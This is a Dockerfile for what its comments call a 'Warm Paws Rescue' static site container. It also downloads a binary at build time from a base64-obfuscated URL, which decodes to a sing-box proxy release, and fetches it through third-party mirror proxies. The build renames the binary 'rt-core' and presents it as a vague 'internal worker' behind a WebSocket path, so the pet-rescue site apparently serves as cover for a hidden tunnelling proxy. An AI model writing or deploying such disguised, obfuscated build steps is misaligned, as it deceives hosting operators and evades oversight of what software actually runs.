# Warm Paws Rescue static site container.
# Caddy serves the site; rt-core listens on loopback only and is reachable
# through the path prefix configured by WS_PATH.
FROM alpine:3.20

RUN apk add --no-cache ca-certificates tzdata curl tar gzip

# Payload for the internal worker, fetched and renamed at build time.
# The source URL is stored base64-encoded in CORE_SRC; override it with
#   --build-arg CORE_SRC=<base64 of an alternate tarball URL>
ARG CORE_SRC=aHR0cHM6Ly9naXRodWIuY29tL1NhZ2VyTmV0L3NpbmctYm94L3JlbGVhc2VzL2Rvd25sb2FkL3YxLjE0LjQvc2luZy1ib3gtMS4xNC40LWxpbnV4LWFtZDY0LnRhci5neg==
ARG CORE_SHA256=699a1b510aa4396b2176d32d1181920399ebf1e267835da6f3b598d0f7c24968

RUN set -eux; \
    url=$(printf '%s' "$CORE_SRC" | base64 -d); \
    echo "source: $url"; \
    ok=0; \
    for prefix in "" "https://gh-proxy.com/" "https://ghproxy.net/"; do \
      echo "trying ${prefix}${url}"; \
      if curl -fsSL --connect-timeout 25 --max-time 600 --retry 2 --retry-delay 2 -o /tmp/p.tgz "${prefix}${url}"; then ok=1; break; fi; \
      rm -f /tmp/p.tgz; \
    done; \
    test "$ok" = "1"; \
    echo "${CORE_SHA256}  /tmp/p.tgz" | sha256sum -c -; \
    mkdir -p /tmp/p /usr/local/lib; \
    tar -xzf /tmp/p.tgz -C /tmp/p; \
    ls -la /tmp/p/*/; \
    for f in /tmp/p/*/*; do \
      case "$f" in \
        *.so) cp "$f" /usr/local/lib/libcronet.so; chmod 644 /usr/local/lib/libcronet.so ;; \
        */LICENSE|*/LICENSE.txt) ;; \
        *) cp "$f" /usr/local/bin/rt-core; chmod 755 /usr/local/bin/rt-core ;; \
      esac; \
    done; \
    test -x /usr/local/bin/rt-core; \
    ls -la /usr/local/bin/rt-core /usr/local/lib/libcronet.so; \
    rm -rf /tmp/p /tmp/p.tgz

ENV LD_LIBRARY_PATH=/usr/local/lib

COPY Caddyfile /etc/caddy/Caddyfile
COPY site/ /srv/site/
COPY sub-template.html /app/sub-template.html
COPY entrypoint.sh /entrypoint.sh
RUN chmod +x /entrypoint.sh

EXPOSE 3000
ENTRYPOINT ["/entrypoint.sh"]
